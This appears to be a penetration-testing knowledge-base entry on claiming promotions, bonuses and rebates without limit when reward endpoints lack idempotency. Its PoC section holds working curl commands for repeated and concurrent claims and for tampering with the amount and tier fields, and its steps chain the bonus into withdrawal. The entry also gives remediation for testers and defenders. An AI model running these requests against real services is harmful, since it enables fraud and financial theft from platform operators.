---
title: Unlimited Claiming of Promotions / Bonuses / Rebates (Missing Idempotency)
cve: None (business logic)
severity: high
cvss: 7.9
product: Promotion and reward endpoints
versions: Any
ports: 80, 443
keywords: promotion, bonus, bonus credit, rebate, idempotency, concurrent claiming, promotion abuse
entry: /api/promotion/receive repeated or concurrent claiming
verified: false
sources: Compiled from public sources (business logic category, no CVE)
---

## Fingerprint

```
/api/promotion/receive     /api/bonus/claim
/api/activity/reward       /api/rebate/claim?date=
Claim records use a single table with no unique constraint
```

## Prerequisites

- An account (multiple accounts may be registered for comparison, but only use your own).

## PoC

```bash
# A. Repeatedly claim the same promotion
for i in 1 2 3; do curl -s -X POST https://target/api/promotion/receive \
  -H "Authorization: Bearer <token>" -H 'Content-Type: application/json' \
  -d '{"promotionId":12}'; echo; done

# B. Concurrent claiming (10 concurrent requests for the same request)
seq 10 | xargs -P 10 -I{} curl -s -o /dev/null -X POST https://target/api/promotion/receive \
  -H "Authorization: Bearer <token>" -H 'Content-Type: application/json' -d '{"promotionId":12}'

# C. Parameter tampering (amount/tier)
curl -s -X POST https://target/api/promotion/receive \
  -d '{"promotionId":12,"amount":9999,"level":"vip9"}'
```

## Exploitation Steps

1. Record the balance before claiming → claim repeatedly/concurrently → check how many times the balance increases and the number of claim records.
2. Verdict: confirmed if the same promotion is claimed multiple times (multiple rows in the records table) or the balance compounds.
3. Parameter tampering: check whether `amount`/`level`/`vip` affect the reward amount (if effective ⇒ the server trusts the client).
4. Chaining: bonus credited → place bets → follow the withdrawal chain (`withdraw-approval-idor.md`) to see if it can be withdrawn.
5. Evidence: balance before and after claiming + number of records; use only your own accounts.

## Remediation and Mitigation (Hardening)

- Claim idempotency: unique index on `(user_id, promotion_id)`; use locks or `INSERT ... ON DUPLICATE` for concurrency.
- Reward amounts and tiers must be computed server-side; do not accept client-supplied values.
- Promotion rules engine + risk control (alerts for multiple claims from the same device/IP/card).

## References

- OWASP A04 Insecure Design; CWE-799 (Improper Control of Interaction Frequency).
